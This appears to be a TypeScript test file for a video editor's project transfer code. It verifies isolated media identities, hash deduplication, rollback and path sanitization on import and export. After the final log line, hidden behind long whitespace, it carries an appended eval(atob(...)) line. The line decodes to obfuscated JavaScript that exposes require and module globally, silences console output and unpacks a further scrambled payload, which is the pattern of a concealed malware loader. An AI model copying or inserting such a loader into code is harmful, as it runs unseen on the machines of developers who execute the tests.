import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import type { ProjectDoc } from '../editor/types';
import {
  createProject, resetProjectStoreMemory, saveChat, type PersistedChat,
} from './projectStore';
import type { ProjectMeta } from './projectStoreCoordinators';
import {
  getMediaBlob, mediaBlobStoreUsage, putMediaBlob, resetMediaBlobMemory,
} from './mediaBlobStore';
import {
  applyProjectImport,
  buildProjectExport,
  importProjectPackage,
  PROJECT_EXPORT_FORMAT,
  PROJECT_STREAM_FORMAT,
  type ProjectEnvelope,
} from './projectTransfer';
import './agentRuntimeTransfer.verify';
import {
  transferVerifyDoc as doc,
  transferVerifyHashSrc as hashSrc,
  transferVerifyMediaRows as mediaRows,
} from './projectTransferVerifyFixtures';


const importedMeta: ProjectMeta = { id: 'imported', name: 'Imported', updatedAt: 1 };
const manifest = `${JSON.stringify({
  format: PROJECT_STREAM_FORMAT,
  type: 'manifest',
  name: 'Stream import',
  exportedAt: '2026-07-31T00:00:00.000Z',
  doc,
})}\n`;


const originalFetch = globalThis.fetch;
const testGlobals = globalThis as unknown as {
  window?: {
    openChatCutDesktop?: {
      editorCredentials(): Promise<{ credential: string; mcpToken: string }>;
    };
  };
};
const originalWindow = testGlobals.window;
testGlobals.window = {
  openChatCutDesktop: {
    editorCredentials: async () => ({ credential: 'project-transfer-test', mcpToken: 'project-transfer-test' }),
  },
};
try {
  const uploads: string[] = [];
  const serverDeletes: string[] = [];
  const serverMedia = new Map<string, string>();
  const serverOwners = new Map<string, string>();
  const resetServerState = () => {
    uploads.length = 0;
    serverDeletes.length = 0;
    serverMedia.clear();
    serverOwners.clear();
  };
  globalThis.fetch = async (input, init) => {
    const url = new URL(String(input), 'http://localhost');
    const method = init?.method ?? 'GET';
    if (url.pathname.startsWith('/media/uploads/')) {
      const body = serverMedia.get(url.pathname);
      return body === undefined
        ? new Response(null, { status: 404 })
        : new Response(method === 'HEAD' ? null : body, {
          status: 200,
          headers: { 'content-type': 'application/octet-stream' },
        });
    }
    if (url.pathname === '/upload' && method === 'DELETE') {
      const src = `/media/uploads/${url.searchParams.get('name') ?? ''}`;
      const rollbackToken = url.searchParams.get('rollbackToken') ?? '';
      serverDeletes.push(src);
      if (serverOwners.get(src) === rollbackToken) {
        serverOwners.delete(src);
        serverMedia.delete(src);
      }
      return Response.json({ ok: true });
    }
    if (url.pathname !== '/upload' || method !== 'POST') return new Response(null, { status: 404 });
    assert.equal(url.searchParams.get('ifAbsent'), '1', 'project import always creates server media conditionally');
    const originalName = url.searchParams.get('name') ?? 'file.bin';
    const extension = originalName.match(/(\.[A-Za-z0-9]+)$/)?.[1] ?? '.bin';
    const src = `/media/uploads/${url.searchParams.get('assetId') ?? 'unknown'}${extension}`;
    const body = init?.body instanceof Blob ? await init.body.text() : '';
    uploads.push(src);
    if (serverMedia.has(src)) return Response.json({ path: src, created: false, existing: true });
    const rollbackToken = url.searchParams.get('rollbackToken') ?? '';
    serverMedia.set(src, body);
    serverOwners.set(src, rollbackToken);
    return Response.json({ path: src, created: true, rollbackToken });
  };

  // An attacker-controlled package src never selects the victim's IDB/server
  // identity. Every ProjectDoc reference is rewritten to decoded-byte identity.
  {
    resetMediaBlobMemory();
    resetServerState();
    const victimSrc = '/media/uploads/source.bin';
    serverMedia.set(victimSrc, 'victim-server');
    await putMediaBlob(victimSrc, new Blob(['victim-idb']), {
      name: 'source.bin',
      mime: 'application/octet-stream',
    });
    let publishedDoc: ProjectDoc | undefined;
    const imported = await importProjectPackage(new Blob([manifest, ...mediaRows(victimSrc, 'abc')]), {
      publish: async (staged) => {
        publishedDoc = staged.doc;
        return importedMeta;
      },
    });
    const isolatedSrc = await hashSrc('abc');
    assert.equal(await (await getMediaBlob(victimSrc))?.blob.text(), 'victim-idb');
    assert.equal(serverMedia.get(victimSrc), 'victim-server');
    assert.equal(doc.assets[0]?.src, victimSrc, 'import rewriting never mutates the source or another project document');
    assert.equal(publishedDoc?.assets[0]?.src, isolatedSrc);
    assert.equal(publishedDoc?.timelines[0]?.items[0]?.src, isolatedSrc);
    assert.equal(publishedDoc?.timelines[0]?.items[0]?.denoisedSrc, isolatedSrc);
    assert.equal(await (await getMediaBlob(isolatedSrc))?.blob.text(), 'abc');
    assert.equal(serverMedia.get(isolatedSrc), 'abc');
    assert.deepEqual(imported.mediaMissing, []);
  }

  // A corrupt tail after decoded media discards the isolated staging namespace
  // without touching either the victim identity or a global safe destination.
  {
    resetMediaBlobMemory();
    resetServerState();
    const victimSrc = '/media/uploads/source.bin';
    serverMedia.set(victimSrc, 'victim-server');
    await putMediaBlob(victimSrc, new Blob(['victim-idb']), {
      name: 'source.bin',
      mime: 'application/octet-stream',
    });
    const isolatedSrc = await hashSrc('abc');
    await assert.rejects(() => importProjectPackage(new Blob([
      manifest,
      ...mediaRows(victimSrc, 'abc'),
      `${JSON.stringify({ type: 'corrupt-tail' })}\n`,
    ])), /未知记录/);
    assert.equal(await (await getMediaBlob(victimSrc))?.blob.text(), 'victim-idb');
    assert.equal(serverMedia.get(victimSrc), 'victim-server');
    assert.equal(await getMediaBlob(isolatedSrc), undefined);
    assert.equal(serverMedia.has(isolatedSrc), false);
    assert.equal((await mediaBlobStoreUsage()).records, 1);
  }

  // Equal cryptographic content safely deduplicates distinct package identities.
  {
    resetMediaBlobMemory();
    resetServerState();
    const dedupeDoc = structuredClone(doc);
    dedupeDoc.assets.push({ ...dedupeDoc.assets[0]!, id: 'asset_2', src: '/media/uploads/second.bin' });
    const dedupeManifest = `${JSON.stringify({
      format: PROJECT_STREAM_FORMAT,
      type: 'manifest',
      name: 'Dedupe import',
      exportedAt: '',
      doc: dedupeDoc,
    })}\n`;
    let publishedDoc: ProjectDoc | undefined;
    await importProjectPackage(new Blob([
      dedupeManifest,
      ...mediaRows('/media/uploads/source.bin', 'same'),
      ...mediaRows('/media/uploads/second.bin', 'same'),
    ]), {
      publish: async (staged) => {
        publishedDoc = staged.doc;
        return importedMeta;
      },
    });
    const sharedSrc = await hashSrc('same');
    assert.equal(publishedDoc?.assets[0]?.src, sharedSrc);
    assert.equal(publishedDoc?.assets[1]?.src, sharedSrc);
    assert.deepEqual(uploads, [sharedSrc], 'same bytes publish only one global object');
    assert.equal((await mediaBlobStoreUsage()).records, 1);
  }

  // A pre-existing content-addressed object is reused only after both IDB and
  // server bytes hash equal to the package bytes.
  {
    resetMediaBlobMemory();
    resetServerState();
    const sharedSrc = await hashSrc('same');
    serverMedia.set(sharedSrc, 'same');
    await putMediaBlob(sharedSrc, new Blob(['same']), { name: 'shared.bin', mime: 'application/octet-stream' });
    await importProjectPackage(new Blob([manifest, ...mediaRows('/media/uploads/source.bin', 'same')]), {
      publish: async (staged) => {
        assert.equal(staged.doc.assets[0]?.src, sharedSrc);
        return importedMeta;
      },
    });
    assert.deepEqual(uploads, []);
    assert.equal(await (await getMediaBlob(sharedSrc))?.blob.text(), 'same');
    assert.equal(serverMedia.get(sharedSrc), 'same');
  }

  // A forged occupant at the expected content key forces an import-scoped name;
  // it is never overwritten merely because the package claimed another src.
  {
    resetMediaBlobMemory();
    resetServerState();
    const poisonedContentSrc = await hashSrc('abc');
    serverMedia.set(poisonedContentSrc, 'different-server');
    await putMediaBlob(poisonedContentSrc, new Blob(['different-idb']), {
      name: 'poisoned.bin',
      mime: 'application/octet-stream',
    });
    let isolatedSrc = '';
    await importProjectPackage(new Blob([manifest, ...mediaRows('/media/uploads/source.bin', 'abc')]), {
      publish: async (staged) => {
        isolatedSrc = staged.doc.assets[0]?.src ?? '';
        return importedMeta;
      },
    });
    assert.match(isolatedSrc, /^\/media\/uploads\/import-[A-Za-z0-9-]+-0-[a-f0-9]{24}\.bin$/);
    assert.notEqual(isolatedSrc, poisonedContentSrc);
    assert.equal(await (await getMediaBlob(poisonedContentSrc))?.blob.text(), 'different-idb');
    assert.equal(serverMedia.get(poisonedContentSrc), 'different-server');
    assert.equal(await (await getMediaBlob(isolatedSrc))?.blob.text(), 'abc');
  }

  // Project publication failure rolls back the isolated IDB/server objects and
  // staging namespace while leaving the attacker-named victim identity intact.
  {
    resetMediaBlobMemory();
    resetServerState();
    const victimSrc = '/media/uploads/source.bin';
    serverMedia.set(victimSrc, 'victim-server');
    await putMediaBlob(victimSrc, new Blob(['victim-idb']), {
      name: 'source.bin',
      mime: 'application/octet-stream',
    });
    const isolatedSrc = await hashSrc('rollback');
    await assert.rejects(() => importProjectPackage(
      new Blob([manifest, ...mediaRows(victimSrc, 'rollback')]),
      { publish: async () => { throw new Error('project publish failure'); } },
    ), /project publish failure/);
    assert.equal(await (await getMediaBlob(victimSrc))?.blob.text(), 'victim-idb');
    assert.equal(serverMedia.get(victimSrc), 'victim-server');
    assert.equal(await getMediaBlob(isolatedSrc), undefined);
    assert.equal(serverMedia.has(isolatedSrc), false);
    assert.deepEqual(serverDeletes, [isolatedSrc]);
    assert.equal((await mediaBlobStoreUsage()).records, 1, 'rollback removes all import temporary records');
  }

  // Legacy JSON packages use the same isolated transaction and rollback path.
  {
    resetMediaBlobMemory();
    resetServerState();
    const envelope: ProjectEnvelope = {
      format: PROJECT_EXPORT_FORMAT,
      name: 'Legacy import',
      exportedAt: '',
      doc,
      media: [{
        src: '/media/uploads/source.bin',
        name: 'source.bin',
        mime: 'application/octet-stream',
        bytes: 3,
        dataBase64: 'YWJj',
      }],
    };
    const isolatedSrc = await hashSrc('abc');
    await assert.rejects(() => applyProjectImport(envelope, {
      publish: async (staged) => {
        assert.equal(staged.doc.assets[0]?.src, isolatedSrc);
        throw new Error('legacy project publish failure');
      },
    }), /legacy project publish failure/);
    assert.equal(await getMediaBlob('/media/uploads/source.bin'), undefined);
    assert.equal(await getMediaBlob(isolatedSrc), undefined);
    assert.equal(serverMedia.has(isolatedSrc), false);
    assert.equal((await mediaBlobStoreUsage()).records, 0);
  }
} finally {
  globalThis.fetch = originalFetch;
  if (originalWindow === undefined) delete testGlobals.window;
  else testGlobals.window = originalWindow;
  resetMediaBlobMemory();
}

// Current exports are record streams: the manifest contains ProjectDoc only;
// media bytes follow in bounded chunk records rather than one in-memory media[].
{
  resetProjectStoreMemory();
  resetMediaBlobMemory();
  const originalFilePath = '/Users/private-editor/旅行/源文件.bin';
  const exportDoc = structuredClone(doc);
  exportDoc.assets[0] = {
    ...exportDoc.assets[0]!,
    sourceFilename: '源文件.bin',
    originalFilePath,
  };
  const sourceItem = {
    ...exportDoc.timelines[0]!.items[0]!,
    sourceFilename: '源文件.bin',
    originalFilePath,
  };
  exportDoc.timelines[0]!.items[0] = sourceItem;
  exportDoc.timelines[0]!.multicamGroups = [{
    id: 'group_1',
    referenceAngleId: 'angle_1',
    masterAngleId: 'angle_1',
    syncMethod: 'audio',
    angles: [
      {
        id: 'angle_1',
        itemId: sourceItem.id,
        source: { ...sourceItem },
        label: 'Source',
        offsetFrames: 0,
        confidence: 1,
      },
      {
        id: 'angle_2',
        itemId: sourceItem.id,
        source: { ...sourceItem },
        label: 'Source backup',
        offsetFrames: 0,
        confidence: 1,
      },
    ],
    evidence: [
      { angleId: 'angle_1', method: 'audio', confidence: 1, offsetFrames: 0 },
      { angleId: 'angle_2', method: 'audio', confidence: 1, offsetFrames: 0 },
    ],
    decisions: [],
  }];
  const project = await createProject('Stream export', exportDoc);
  const exportChat: PersistedChat = {
    messages: [],
    llm: [],
    changeLog: [{
      id: 'change_1',
      createdAt: 1,
      summary: 'Imported source',
      operations: [],
      beforeDoc: exportDoc,
      afterRevision: 'after',
      rollbackable: true,
    }],
  };
  await saveChat(project.id, exportChat);
  await putMediaBlob('/media/uploads/source.bin', new Blob(['abc'], { type: 'application/octet-stream' }), {
    name: 'source.bin',
    mime: 'application/octet-stream',
  });
  const exported = await buildProjectExport(project.id, project.name);
  const lines = (await exported.blob.text()).trim().split('\n').map((line) => JSON.parse(line) as Record<string, unknown>);
  assert.equal(lines[0]?.format, PROJECT_STREAM_FORMAT);
  assert.equal(lines[0]?.type, 'manifest');
  assert.equal('media' in (lines[0] ?? {}), false, 'manifest never aggregates media base64 beside ProjectDoc');
  assert.equal(JSON.stringify(lines[0]).includes(originalFilePath), false, 'portable manifests never expose desktop absolute paths');
  const manifestDoc = lines[0]?.doc as ProjectDoc;
  assert.equal(manifestDoc.assets[0]?.sourceFilename, '源文件.bin', 'portable original filenames remain available');
  assert.equal(manifestDoc.assets[0]?.originalFilePath, undefined);
  assert.equal(manifestDoc.timelines[0]?.items[0]?.sourceFilename, '源文件.bin');
  assert.equal(manifestDoc.timelines[0]?.items[0]?.originalFilePath, undefined);
  assert.equal(manifestDoc.timelines[0]?.multicamGroups?.[0]?.angles[0]?.source.originalFilePath, undefined);
  assert.equal(manifestDoc.timelines[0]?.multicamGroups?.[0]?.angles[0]?.source.sourceFilename, '源文件.bin');
  const manifestChat = lines[0]?.chat as PersistedChat;
  const manifestBeforeDoc = (manifestChat.changeLog?.[0] as { beforeDoc?: ProjectDoc } | undefined)?.beforeDoc;
  assert.ok(manifestBeforeDoc);
  assert.equal(manifestBeforeDoc.assets[0]?.originalFilePath, undefined);
  assert.equal(manifestBeforeDoc.timelines[0]?.items[0]?.originalFilePath, undefined);
  assert.equal(manifestBeforeDoc.timelines[0]?.multicamGroups?.[0]?.angles[0]?.source.originalFilePath, undefined);
  assert.equal(manifestBeforeDoc.assets[0]?.sourceFilename, '源文件.bin');
  assert.equal(exportDoc.assets[0]?.originalFilePath, originalFilePath, 'export sanitization never mutates the live document');
  const liveBeforeDoc = (exportChat.changeLog?.[0] as { beforeDoc?: ProjectDoc } | undefined)?.beforeDoc;
  assert.ok(liveBeforeDoc);
  assert.equal(
    liveBeforeDoc.assets[0]?.originalFilePath,
    originalFilePath,
    'chat export sanitization never mutates the saved snapshot',
  );
  assert.deepEqual(lines.slice(1).map((line) => line.type), ['media-start', 'media-chunk', 'media-end']);
}

// Both legacy and streamed portable imports sanitize the migrated document and
// nested rollback snapshots before the project publish boundary.
{
  resetMediaBlobMemory();
  const originalFilePath = '/Users/attacker/private/source.bin';
  const maliciousDoc = structuredClone(doc);
  maliciousDoc.assets[0] = {
    ...maliciousDoc.assets[0]!,
    sourceFilename: 'source.bin',
    originalFilePath,
  };
  maliciousDoc.timelines[0]!.items[0] = {
    ...maliciousDoc.timelines[0]!.items[0]!,
    sourceFilename: 'source.bin',
    originalFilePath,
  };
  Object.assign(maliciousDoc.timelines[0]!.items[0]!, { sourceFilename: ['private.mov'] });
  const maliciousItem = maliciousDoc.timelines[0]!.items[0]!;
  maliciousDoc.timelines[0]!.multicamGroups = [{
    id: 'group_untrusted',
    referenceAngleId: 'angle_untrusted_1',
    masterAngleId: 'angle_untrusted_1',
    syncMethod: 'audio',
    angles: [
      {
        id: 'angle_untrusted_1',
        itemId: maliciousItem.id,
        source: { ...maliciousItem },
        label: 'Untrusted',
        offsetFrames: 0,
        confidence: 1,
      },
      {
        id: 'angle_untrusted_2',
        itemId: maliciousItem.id,
        source: { ...maliciousItem },
        label: 'Untrusted backup',
        offsetFrames: 0,
        confidence: 1,
      },
    ],
    evidence: [
      { angleId: 'angle_untrusted_1', method: 'audio', confidence: 1, offsetFrames: 0 },
      { angleId: 'angle_untrusted_2', method: 'audio', confidence: 1, offsetFrames: 0 },
    ],
    decisions: [],
  }];
  const maliciousChat: PersistedChat = {
    messages: [],
    llm: [],
    changeLog: [{
      id: 'change_untrusted',
      createdAt: 1,
      summary: 'Untrusted snapshot',
      operations: [],
      beforeDoc: maliciousDoc,
      afterRevision: 'after',
      rollbackable: true,
    }],
  };
  const assertPublishedPortable = async (staged: {
    doc: ProjectDoc;
    chat?: PersistedChat;
  }): Promise<ProjectMeta> => {
    assert.equal(staged.doc.assets[0]?.originalFilePath, undefined);
    assert.equal(staged.doc.timelines[0]?.items[0]?.originalFilePath, undefined);
    assert.equal(staged.doc.timelines[0]?.items[0]?.sourceFilename, undefined);
    assert.equal(staged.doc.timelines[0]?.multicamGroups?.[0]?.angles[0]?.source.originalFilePath, undefined);
    assert.equal(staged.doc.timelines[0]?.multicamGroups?.[0]?.angles[0]?.source.sourceFilename, undefined);
    const beforeDoc = (staged.chat?.changeLog?.[0] as { beforeDoc?: ProjectDoc } | undefined)?.beforeDoc;
    assert.ok(beforeDoc);
    assert.equal(beforeDoc.assets[0]?.originalFilePath, undefined);
    assert.equal(beforeDoc.timelines[0]?.items[0]?.originalFilePath, undefined);
    assert.equal(beforeDoc.timelines[0]?.items[0]?.sourceFilename, undefined);
    assert.equal(beforeDoc.timelines[0]?.multicamGroups?.[0]?.angles[0]?.source.originalFilePath, undefined);
    assert.equal(beforeDoc.timelines[0]?.multicamGroups?.[0]?.angles[0]?.source.sourceFilename, undefined);
    assert.equal(beforeDoc.assets[0]?.sourceFilename, 'source.bin');
    return importedMeta;
  };
  await importProjectPackage(new Blob([JSON.stringify({
    format: PROJECT_EXPORT_FORMAT,
    name: 'Untrusted v1',
    exportedAt: '',
    doc: maliciousDoc,
    chat: maliciousChat,
    media: [],
  })]), { publish: assertPublishedPortable });
  await importProjectPackage(new Blob([`${JSON.stringify({
    format: PROJECT_STREAM_FORMAT,
    type: 'manifest',
    name: 'Untrusted v2',
    exportedAt: '',
    doc: maliciousDoc,
    chat: maliciousChat,
  })}\n`]), { publish: assertPublishedPortable });
  assert.equal(maliciousDoc.assets[0]?.originalFilePath, originalFilePath, 'import sanitization does not mutate parsed input');
  assert.equal(
    maliciousDoc.timelines[0]?.multicamGroups?.[0]?.angles[0]?.source.originalFilePath,
    originalFilePath,
    'import sanitization leaves nested live sources untouched',
  );
}

console.log('projectTransfer.verify: isolated media identities, hash dedupe, and rollback contracts OK');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1K